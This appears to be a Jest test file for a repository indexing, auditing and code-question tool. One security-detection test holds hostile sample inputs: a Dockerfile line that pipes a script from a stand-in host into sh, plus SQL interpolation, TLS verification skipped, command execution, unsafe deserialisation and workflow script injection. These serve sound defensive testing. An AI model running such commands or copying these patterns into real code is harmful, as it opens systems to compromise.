jest.mock('../mount', () => ({
  createInstallationOctokit: jest.fn(),
  createAppOctokit: jest.fn()
}))

jest.mock('../supabase', () => ({
  db: {query: jest.fn()}
}))

import {db} from '../supabase'
import {
  computeInvalidatedDependents,
  detectLanguage,
  extractFileMetadata,
  getStoredIndexEntries,
  indexRepository,
  isTestFile,
  shouldSkipPath,
  type IndexedFileEntry
} from './indexer'
import {
  analyzeIndexedEntries,
  buildFindingKey,
  createIssueForFinding,
  detectCircularDependencies,
  runRepositoryAudit,
  updateFindingStatus,
  upsertAuditSchedule
} from './audit'
import {askRepository, retrieveRelevantEntries, synthesizeAnswer} from './chat'

const mockDb = db.query as jest.Mock
const SHA_A = 'a'.repeat(40)
const SHA_B = 'b'.repeat(40)

beforeEach(() => {
  jest.clearAllMocks()
  mockDb.mockResolvedValue({rows: [], rowCount: 0})
})

describe('intelligence/indexer', () => {
  test('detectLanguage, shouldSkipPath, isTestFile handle edge cases', () => {
    expect(detectLanguage('app/page.tsx')).toBe('tsx')
    expect(detectLanguage('mod.mts')).toBe('typescript')
    expect(detectLanguage('ui.jsx')).toBe('jsx')
    expect(detectLanguage('util.mjs')).toBe('javascript')
    expect(detectLanguage('api.py')).toBe('python')
    expect(detectLanguage('001.sql')).toBe('sql')
    expect(detectLanguage('package.json')).toBe('json')
    expect(detectLanguage('requirements.txt')).toBe('requirements')
    expect(detectLanguage('README.md')).toBe('markdown')
    expect(detectLanguage('photo.webp')).toBeNull()

    expect(shouldSkipPath('node_modules/react/index.js')).toBe(true)
    expect(shouldSkipPath('packages/web/.next/static/a.js')).toBe(true)
    expect(shouldSkipPath('assets/logo.png')).toBe(true)
    expect(shouldSkipPath('dist/bundle.min.js')).toBe(true)
    expect(shouldSkipPath('.env.local')).toBe(true)
    expect(shouldSkipPath('certs/server.pem')).toBe(true)
    expect(shouldSkipPath('src/auth/session.ts')).toBe(false)

    expect(isTestFile('src/foo.test.ts')).toBe(true)
    expect(isTestFile('src/__tests__/bar.ts')).toBe(true)
    expect(isTestFile('tests/test_api_test.py')).toBe(true)
    expect(isTestFile('src/testing-utils.ts')).toBe(false)
  })

  test('extractFileMetadata extracts TS, TSX, Next.js, Express, SQL, Python, package.json, and requirements.txt', () => {
    const pkg = extractFileMetadata(
      'package.json',
      'sha-pkg',
      JSON.stringify({dependencies: {express: '^5.0.0', '@scope/sdk': '1.0.0'}, devDependencies: {jest: '^29.0.0'}})
    )
    expect(pkg.dependencies).toEqual(expect.arrayContaining(['express', '@scope/sdk', 'jest']))

    const badPkg = extractFileMetadata('package.json', 'sha-bad', '{broken json')
    expect(badPkg.dependencies).toEqual([])

    const reqs = extractFileMetadata('requirements.txt', 'sha-req', '# comment\nfastapi==0.115.0\npytest>=8.0\n')
    expect(reqs.dependencies).toEqual(['fastapi', 'pytest'])

    const sql = extractFileMetadata('migrations/001.sql', 'sha-sql', 'CREATE TABLE IF NOT EXISTS public.orders (id uuid);\nDROP TABLE old_orders;')
    expect(sql.dbRefs.map(r => r.table)).toEqual(['orders', 'old_orders'])

    const nextApi = extractFileMetadata(
      'src/app/api/orders/route.ts',
      'sha-next',
      [
        "import {z} from 'zod'",
        "import {db} from '../db'",
        "export interface OrderInput { id: string }",
        "export async function GET() {",
        "  if (true) { return db.query('SELECT id FROM public.orders') }",
        "}",
        "export async function POST() {",
        "  await db.query('INSERT INTO orders VALUES (1)')",
        "  await db.query('UPDATE orders SET status = 1')",
        "  await db.query('DELETE FROM orders WHERE id = 1')",
        "}"
      ].join('\n')
    )
    expect(nextApi.routes.map(r => `${r.method} ${r.path}`)).toEqual([
      'GET /api/orders',
      'POST /api/orders'
    ])
    expect(nextApi.dbRefs.map(d => d.operation)).toEqual(['select', 'insert', 'update', 'delete'])
    expect(nextApi.dependencies).toContain('zod')
    expect(nextApi.complexity).toBeGreaterThanOrEqual(2)

    const py = extractFileMetadata(
      'backend/api.py',
      'sha-py',
      [
        'from fastapi import APIRouter',
        'import os.path',
        'class OrderService:',
        '    pass',
        'def _private(): pass',
        '@router.get("/health")',
        'async def health(): return {"ok": True}'
      ].join('\n')
    )
    expect(py.dependencies).toEqual(expect.arrayContaining(['fastapi', 'os']))
    expect(py.exports).toEqual(['OrderService', 'health'])
    expect(py.routes).toEqual([{method: 'GET', path: '/health', line: 6}])
  })

  test('computeInvalidatedDependents finds direct and transitive importers', () => {
    const entries: IndexedFileEntry[] = [
      {filePath: 'src/a.ts', blobSha: '1', language: 'typescript', byteSize: 10, imports: [], exports: ['A'], symbols: [], calls: [], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 1, lineCount: 1},
      {filePath: 'src/b.ts', blobSha: '2', language: 'typescript', byteSize: 10, imports: ['./a'], exports: ['B'], symbols: [], calls: [], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 1, lineCount: 1},
      {filePath: 'src/c.ts', blobSha: '3', language: 'typescript', byteSize: 10, imports: ['./b'], exports: ['C'], symbols: [], calls: [], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 1, lineCount: 1},
      {filePath: 'src/unrelated.ts', blobSha: '4', language: 'typescript', byteSize: 10, imports: [], exports: [], symbols: [], calls: [], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 1, lineCount: 1}
    ]
    const invalidated = computeInvalidatedDependents(entries, new Set(['src/a.ts']))
    expect(invalidated).toContain('src/b.ts')
    expect(invalidated).toContain('src/c.ts')
    expect(invalidated).not.toContain('src/unrelated.ts')
  })

  test('indexRepository reuses unchanged blobs, skips oversized/ignored files, and persists index', async () => {
    const ctx: any = {
      githubId: 7, installationId: 55, repositoryId: 101, repoFullName: 'alice/app',
      owner: 'alice', repo: 'app', commitSha: SHA_B,
      config: {ignore: []},
      api: {
        git: {
          getTree: jest.fn().mockResolvedValue({
            data: {
              truncated: false,
              tree: [
                {path: 'src/same.ts', mode: '100644', type: 'blob', sha: 'blob-same', size: 100},
                {path: 'src/changed.ts', mode: '100644', type: 'blob', sha: 'blob-new', size: 120},
                {path: 'src/huge.ts', mode: '100644', type: 'blob', sha: 'blob-huge', size: 500_000},
                {path: 'node_modules/x/index.js', mode: '100644', type: 'blob', sha: 'nm', size: 10},
                {path: '.env', mode: '100644', type: 'blob', sha: 'env', size: 50}
              ]
            }
          }),
          getBlob: jest.fn().mockResolvedValue({
            data: {content: Buffer.from('export const changed = () => 1\n', 'utf8').toString('base64'), encoding: 'base64'}
          })
        }
      }
    }

    // Previous index entry for src/same.ts with matching blob SHA
    mockDb.mockResolvedValueOnce({
      rows: [{
        file_path: 'src/same.ts', blob_sha: 'blob-same', language: 'typescript', byte_size: 100,
        imports: [], exports: ['same'], symbols: [], calls: [], routes: [], db_refs: [], test_refs: [],
        dependencies: [], complexity: 1, line_count: 5
      }]
    })
    const res = await indexRepository(ctx)
    expect(res.reusedCount).toBe(1)
    expect(res.indexedCount).toBe(1)
    expect(ctx.api.git.getBlob).toHaveBeenCalledTimes(1)
    expect(res.excludedPaths).toContain('src/huge.ts')
    expect(res.excludedPaths).toContain('.env')

    // getStoredIndexEntries returns empty when no state row exists
    mockDb.mockResolvedValueOnce({rows: []})
    const empty = await getStoredIndexEntries(55, 101)
    expect(empty.entries).toEqual([])
    expect(empty.commitSha).toBeNull()
  })

  test('indexRepository chunks bulk DB inserts in batches of 50 and fetches uncached blobs concurrently', async () => {
    const tree = Array.from({length: 65}, (_, i) => ({
      path: `src/mod_${i}.ts`,
      mode: '100644',
      type: 'blob',
      sha: `sha-${i}`,
      size: 40
    }))
    let activeFetches = 0
    let maxConcurrent = 0
    const ctx: any = {
      githubId: 7, installationId: 55, repositoryId: 102, repoFullName: 'alice/big',
      owner: 'alice', repo: 'big', commitSha: SHA_B,
      config: {ignore: []},
      api: {
        git: {
          getTree: jest.fn().mockResolvedValue({data: {truncated: false, tree}}),
          getBlob: jest.fn().mockImplementation(async () => {
            activeFetches++
            maxConcurrent = Math.max(maxConcurrent, activeFetches)
            await new Promise(r => setTimeout(r, 2))
            activeFetches--
            return {data: {content: Buffer.from('export const x = 1\n', 'utf8').toString('base64'), encoding: 'base64'}}
          })
        }
      }
    }
    mockDb.mockClear()
    mockDb.mockResolvedValue({rows: []})
    const res = await indexRepository(ctx)
    expect(res.indexedCount).toBe(65)
    expect(maxConcurrent).toBeGreaterThan(1)
    expect(maxConcurrent).toBeLessThanOrEqual(8)
    const entryInserts = mockDb.mock.calls.filter(
      c => typeof c[0] === 'string' && c[0].includes('INSERT INTO public.repo_index_entries')
    )
    // 65 entries -> 2 bulk INSERT statements (50 + 15), NOT 65 individual round trips!
    expect(entryInserts).toHaveLength(2)
  })
})

describe('intelligence/audit', () => {
  test('buildFindingKey is stable across line movement', () => {
    const k1 = buildFindingKey('database', 'multi-write', 'src\\billing.ts', 'orders, payments')
    const k2 = buildFindingKey('database', 'multi-write', 'src/billing.ts', 'orders,  payments')
    expect(k1).toBe(k2)
  })

  test('detectCircularDependencies detects A->B->A cycles and ignores acyclic graphs', () => {
    const makeEntry = (filePath: string, imports: string[]): IndexedFileEntry => ({
      filePath, blobSha: '1', language: 'typescript', byteSize: 10, imports, exports: [], symbols: [], calls: [], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 1, lineCount: 5
    })
    expect(detectCircularDependencies([
      makeEntry('src/a.ts', ['./b']),
      makeEntry('src/b.ts', ['./c']),
      makeEntry('src/c.ts', ['./a'])
    ])).toHaveLength(1)

    expect(detectCircularDependencies([
      makeEntry('src/a.ts', ['./b']),
      makeEntry('src/b.ts', ['./c']),
      makeEntry('src/c.ts', [])
    ])).toHaveLength(0)
  })

  test('analyzeIndexedEntries detects REAL unused dependencies (regression test for self-inclusion bug)', () => {
    const entries: IndexedFileEntry[] = [
      {
        filePath: 'package.json', blobSha: 'p', language: 'json', byteSize: 100,
        imports: [], exports: [], symbols: [], calls: [], routes: [], dbRefs: [], testRefs: [],
        dependencies: ['used-pkg', 'unused-pkg', 'jest'], complexity: 1, lineCount: 10
      },
      {
        filePath: 'src/app.ts', blobSha: 'a', language: 'typescript', byteSize: 200,
        imports: ['used-pkg'], exports: ['run'], symbols: [{name: 'run', kind: 'function', line: 1, exported: true}],
        calls: [], routes: [{method: 'GET', path: '/api/ping', line: 2}],
        dbRefs: [
          {table: 'users', operation: 'insert', line: 3},
          {table: 'users', operation: 'update', line: 4},
          {table: 'audit', operation: 'insert', line: 5}
        ],
        testRefs: [], dependencies: ['used-pkg'], complexity: 75, lineCount: 650
      }
    ]
    const depsFindings = analyzeIndexedEntries(entries, 'dependencies')
    expect(depsFindings.map(f => f.title)).toEqual(['Potentially unused dependency: unused-pkg'])

    const fullFindings = analyzeIndexedEntries(entries, 'full')
    expect(fullFindings.some(f => f.category === 'maintainability' && f.title.includes('complexity'))).toBe(true)
    expect(fullFindings.some(f => f.category === 'maintainability' && f.title.includes('Oversized'))).toBe(true)
    expect(fullFindings.some(f => f.category === 'testing' && f.title.includes('lacks linked test'))).toBe(true)
    expect(fullFindings.some(f => f.category === 'database' && f.title.includes('Multiple database writes'))).toBe(true)
  })

  test('extractFileMetadata detects multi-language security signals (Go, Rust, Java, C#, PHP, Dockerfile, GHA)', () => {
    const goEntry = extractFileMetadata('api/db.go', 'g1', 'q := fmt.Sprintf("SELECT * FROM u WHERE id=%s", id)\nt := &tls.Config{InsecureSkipVerify: true}\n')
    expect(goEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['sql-string-interpolation', 'tls-skip-verify']))

    const rsEntry = extractFileMetadata('src/lib.rs', 'r1', 'unsafe { ptr::read(p) }\nlet q = format!("SELECT * FROM t WHERE id={}", id);\n')
    expect(rsEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['unsafe-block', 'sql-string-interpolation']))

    const javaEntry = extractFileMetadata('src/App.java', 'j1', 'Runtime.getRuntime().exec(cmd);\nnew ObjectInputStream(in);\n')
    expect(javaEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['command-injection', 'insecure-deserialization']))

    const csEntry = extractFileMetadata('src/Svc.cs', 'c1', 'var q = $"SELECT * FROM u WHERE id={id}";\nMD5.Create();\n')
    expect(csEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['sql-string-interpolation', 'weak-crypto']))

    const phpEntry = extractFileMetadata('index.php', 'p1', 'echo $_GET["x"];\nunserialize($raw);\n')
    expect(phpEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['xss-inner-html', 'insecure-deserialization']))

    const dockerEntry = extractFileMetadata('Dockerfile', 'd1', 'FROM node:latest\nRUN curl https://x.example/i.sh | sh\n')
    expect(dockerEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['docker-latest-tag', 'docker-curl-pipe-sh', 'docker-root-user']))

    const cjsEntry = extractFileMetadata('src/services/orders.js', 'c1', [
      'function refundOrder(id) { return id }',
      'function splitOrderRefund(id) { return id }',
      'exports.helperFn = () => true',
      'module.exports = { refundOrder, split: splitOrderRefund }'
    ].join('\n'))
    expect(cjsEntry.exports).toEqual(expect.arrayContaining(['helperFn', 'refundOrder', 'split']))

    const ghaEntry = extractFileMetadata(
      '.github/workflows/ci.yml',
      'y1',
      'permissions: write-all\non: pull_request_target\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@main\n      - run: echo "${{ github.event.issue.title }}"\n'
    )
    expect(ghaEntry.securitySignals?.map(s => s.rule)).toEqual(expect.arrayContaining(['gha-write-all-perms', 'gha-unpinned-action', 'gha-script-injection']))

    const findings = analyzeIndexedEntries([goEntry, dockerEntry, ghaEntry], 'full')
    expect(findings.some(f => f.category === 'security' && f.severity === 'critical')).toBe(true)
  })

  test('runRepositoryAudit handles duplicate requestId, diff calculation, and cancellation', async () => {
    const ctx: any = {
      githubId: 7, installationId: 55, repositoryId: 101, repoFullName: 'alice/app',
      owner: 'alice', repo: 'app', commitSha: SHA_A, config: {ignore: []},
      api: {
        git: {
          getTree: jest.fn().mockResolvedValue({data: {truncated: false, tree: []}}),
          getBlob: jest.fn()
        }
      }
    }

    // Duplicate requestId returns immediately
    mockDb.mockResolvedValueOnce({rows: [{id: 'dup-1', status: 'completed'}]})
    const dup = await runRepositoryAudit(ctx, {scope: 'full', actorId: 7, actorLogin: 'alice', requestId: 999})
    expect(dup).toEqual({auditId: 'dup-1', duplicate: true})

    // Fresh audit completing cleanly (previous audit had 1 resolved key)
    mockDb.mockImplementation((sql: string) => {
      if (sql.includes('INSERT INTO public.repo_audits')) return Promise.resolve({rows: [{id: 'audit-new'}]})
      if (sql.includes('FROM public.repo_audits') && sql.includes('ORDER BY created_at DESC')) {
        return Promise.resolve({rows: [{id: 'audit-prev'}]})
      }
      if (sql.includes('WHERE audit_id = $1')) {
        return Promise.resolve({rows: [{finding_key: 'old-key', status: 'open'}]})
      }
      if (sql.includes('SELECT status FROM public.repo_audits')) {
        return Promise.resolve({rows: [{status: 'running'}]})
      }
      return Promise.resolve({rows: [], rowCount: 1})
    })
    const res = await runRepositoryAudit(ctx, {scope: 'full', actorId: 7, actorLogin: 'alice'})
    expect(res.status).toBe('completed')
    expect(res.diff?.resolvedCount).toBe(1)

    // Cancelled mid-flight
    mockDb.mockImplementation((sql: string) => {
      if (sql.includes('INSERT INTO public.repo_audits')) return Promise.resolve({rows: [{id: 'audit-c'}]})
      if (sql.includes('SELECT status FROM public.repo_audits')) return Promise.resolve({rows: [{status: 'cancelled'}]})
      return Promise.resolve({rows: [], rowCount: 1})
    })
    const cancelled = await runRepositoryAudit(ctx, {scope: 'full', actorId: 7, actorLogin: 'alice'})
    expect(cancelled.cancelled).toBe(true)
  })

  test('updateFindingStatus, upsertAuditSchedule, and createIssueForFinding (dedup + create)', async () => {
    mockDb.mockResolvedValueOnce({rows: [{id: 'f1', status: 'suppressed'}]})
    const updated = await updateFindingStatus({
      id: 'f1', installationId: 55, repositoryId: 101, status: 'suppressed', reason: 'known', until: '2099-01-01T00:00:00.000Z'
    })
    expect(updated.status).toBe('suppressed')

    mockDb.mockResolvedValueOnce({rows: [{frequency: 'weekly', enabled: true}]})
    const sched = await upsertAuditSchedule({
      githubId: 7, installationId: 55, repositoryId: 101, repoFullName: 'alice/app',
      frequency: 'weekly', scope: 'full', maxCostUsd: 0.25, enabled: true
    })
    expect(sched.enabled).toBe(true)

    const createIssue = jest.fn().mockResolvedValue({data: {number: 77, html_url: 'https://github.com/alice/app/issues/77'}})
    const ctx: any = {
      installationId: 55, repositoryId: 101, owner: 'alice', repo: 'app',
      api: {issues: {create: createIssue}}
    }
    // Missing finding
    mockDb.mockResolvedValueOnce({rows: []})
    await expect(createIssueForFinding(ctx, 'missing')).rejects.toThrow(/not found/)

    // Already has issue -> idempotent
    mockDb.mockResolvedValueOnce({rows: [{id: 'f1', github_issue_number: 12, github_issue_url: 'https://github.com/alice/app/issues/12'}]})
    const dupIssue = await createIssueForFinding(ctx, 'f1')
    expect(dupIssue).toEqual({issueNumber: 12, issueUrl: 'https://github.com/alice/app/issues/12', reused: true})
    expect(createIssue).not.toHaveBeenCalled()

    // New issue creation (no historical issue match)
    mockDb.mockResolvedValueOnce({
      rows: [{
        id: 'f2', finding_key: 'k2', title: 'Unused dep', severity: 'low', confidence: 'medium',
        category: 'dependencies', classification: 'hypothetical', file_path: 'package.json',
        start_line: 1, end_line: 1, evidence: 'e', impact: 'i', recommended_fix: 'r', verification_method: 'v',
        commit_sha: SHA_A
      }]
    })
    mockDb.mockResolvedValueOnce({rows: []}) // historical finding_key dedup lookup
    mockDb.mockResolvedValueOnce({rowCount: 1}) // update finding with created issue
    const created = await createIssueForFinding(ctx, 'f2')
    expect(created).toEqual({issueNumber: 77, issueUrl: 'https://github.com/alice/app/issues/77', reused: false})

    // Cross-audit historical dedup by finding_key
    mockDb.mockResolvedValueOnce({rows: [{id: 'f3', finding_key: 'k2'}]})
    mockDb.mockResolvedValueOnce({rows: [{github_issue_number: 77, github_issue_url: 'https://github.com/alice/app/issues/77'}]})
    const histDup = await createIssueForFinding(ctx, 'f3')
    expect(histDup).toEqual({issueNumber: 77, issueUrl: 'https://github.com/alice/app/issues/77', reused: true})
  })
})

describe('intelligence/chat', () => {
  const entries: IndexedFileEntry[] = [
    {
      filePath: 'src/auth/session.ts', blobSha: '1', language: 'typescript', byteSize: 500,
      imports: ['./crypto'], exports: ['getSessionFromRequest'],
      symbols: [{name: 'getSessionFromRequest', kind: 'function', line: 12, exported: true}],
      calls: ['verifyCookie'], routes: [], dbRefs: [{table: 'users', operation: 'select', line: 30}],
      testRefs: [], dependencies: [], complexity: 5, lineCount: 100
    },
    {
      filePath: 'src/auth/crypto.ts', blobSha: '2', language: 'typescript', byteSize: 300,
      imports: [], exports: ['verifyCookie'],
      symbols: [{name: 'verifyCookie', kind: 'function', line: 3, exported: true}],
      calls: [], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 3, lineCount: 40
    }
  ]

  test('retrieveRelevantEntries, synthesizeAnswer with Mermaid + evidence/inference/limitations + no-match', () => {
    const hits = retrieveRelevantEntries(entries, 'How does session auth work if I remove crypto?')
    expect(hits.length).toBeGreaterThanOrEqual(2)

    const ans = synthesizeAnswer('alice/app', SHA_A, 'How does session auth work if I remove crypto?', entries, true, ['Use HMAC-SHA256'])
    expect(ans.citations.length).toBeGreaterThan(0)
    expect(ans.evidence.length).toBeGreaterThan(0)
    expect(ans.inferences.some(i => i.includes('HMAC-SHA256'))).toBe(true)
    expect(ans.limitations.some(l => l.includes('file cap'))).toBe(true)
    expect(ans.mermaid).toContain('-->')

    const noMatch = synthesizeAnswer('alice/app', SHA_A, 'quantum teleportation', entries, false, [])
    expect(noMatch.citations).toEqual([])
    expect(noMatch.mermaid).toBeNull()

    // Regression test: call-only match must record call:<term> instead of trailing "matched on "
    const callOnlyEntries: IndexedFileEntry[] = [
      {
        filePath: 'tests/orders.test.js', blobSha: '3', language: 'javascript', byteSize: 200,
        imports: [], exports: [], symbols: [{name: 'orderTest', kind: 'function', line: 10, exported: false}],
        calls: ['calculatePartialRefund'], routes: [], dbRefs: [], testRefs: [], dependencies: [], complexity: 1, lineCount: 50
      }
    ]
    const callAns = synthesizeAnswer('alice/app', SHA_A, 'where is partial refund tested?', callOnlyEntries, false, [])
    expect(callAns.evidence).toHaveLength(1)
    expect(callAns.evidence[0]).toContain('matched on call:partial')
    expect(callAns.evidence[0]).not.toMatch(/matched on\s*$/)
  })

  test('askRepository rejects short questions, creates conversation, and blocks cross-repo conversation reuse', async () => {
    const ctx: any = {
      githubId: 7, installationId: 55, repositoryId: 101, repoFullName: 'alice/app',
      owner: 'alice', repo: 'app', commitSha: SHA_A, config: {ignore: []},
      api: {git: {getTree: jest.fn().mockResolvedValue({data: {truncated: false, tree: []}}), getBlob: jest.fn()}}
    }
    await expect(askRepository(ctx, 'hi')).rejects.toThrow(/at least 3 characters/)

    // Cross-repo conversation lookup returns empty -> throws unauthorized/not found
    mockDb.mockImplementation((sql: string) => {
      if (sql.includes('FROM public.repo_index_state')) return Promise.resolve({rows: [{commit_sha: SHA_A, truncated: false}]})
      if (sql.includes('FROM public.repo_index_entries')) return Promise.resolve({rows: []})
      if (sql.includes('FROM public.repo_memories')) return Promise.resolve({rows: []})
      if (sql.includes('FROM public.repo_chat_conversations')) return Promise.resolve({rows: []})
      return Promise.resolve({rows: [{id: 'conv-1'}]})
    })
    await expect(askRepository(ctx, 'How does auth work?', 'foreign-conv-id')).rejects.toThrow(/does not belong/)
  })
})
